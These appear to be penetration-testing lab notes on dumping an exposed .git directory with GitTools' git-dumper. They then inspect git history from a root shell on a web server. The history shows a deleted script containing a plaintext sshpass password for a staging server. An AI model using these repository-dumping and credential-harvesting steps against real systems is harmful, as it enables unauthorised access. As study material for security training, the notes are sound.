### Dumping the Git Repository

We clone the GitTools repository to our attack machine.

```
$ git clone https://github.com/internetwache/GitTools.git
Cloning into 'GitTools'...
remote: Enumerating objects: 242, done.
remote: Counting objects: 100% (33/33), done.
remote: Compressing objects: 100% (26/26), done.
remote: Total 242 (delta 9), reused 14 (delta 4), pack-reused 209
Receiving objects: 100% (242/242), 56.48 KiB | 602.00 KiB/s, done.
Resolving deltas: 100% (88/88), done.
```

Now we can use `git-dumper` to dump the contents of `.git`.

```
$ cd GitTools/Dumper
$ ./git-dumper http://files.flower.pg/.git dest-dir
```

Within the dumped repository, we examine the `config.php` file and find an admin user’s password hash.

```
cd /home/.../Tools/GitTools/Dumper/breakout/
```

```
git checkout .
```

```
git restore .
```


### Git Logs/Commit
```
root@websrv1:/home/daniela# cd /srv/www/wordpress/

root@websrv1:/srv/www/wordpress# git status
HEAD detached at 612ff57
nothing to commit, working tree clean

root@websrv1:/srv/www/wordpress# git log
commit 612ff5783cc5dbd1e0e008523dba83374a84aaf1 (HEAD -> master)
Author: root <root@websrv1>
Date:   Tue Sep 27 14:26:15 2022 +0000

    Removed staging script and internal network access

commit f82147bb0877fa6b5d8e80cf33da7b8f757d11dd
Author: root <root@websrv1>
Date:   Tue Sep 27 14:24:28 2022 +0000

    initial commit
```


```
root@websrv1:/srv/www/wordpress# git show 612ff5783cc5dbd1e0e008523dba83374a84aaf1
commit 612ff5783cc5dbd1e0e008523dba83374a84aaf1 (HEAD, master)
Author: root <root@websrv1>
Date:   Tue Sep 27 14:26:15 2022 +0000

    Removed staging script and internal network access

diff --git a/fetch_current.sh b/fetch_current.sh
deleted file mode 100644
index 25667c7..0000000
--- a/fetch_current.sh
+++ /dev/null
@@ -1,6 +0,0 @@
-#!/bin/bash
-
-# Script to obtain the current state of the web app from the staging server
-
-sshpass -p "dqsTwTpZPn#nL" rsync john@192.168.50.245:/current_webapp/ /srv/www/wordpress/
-
```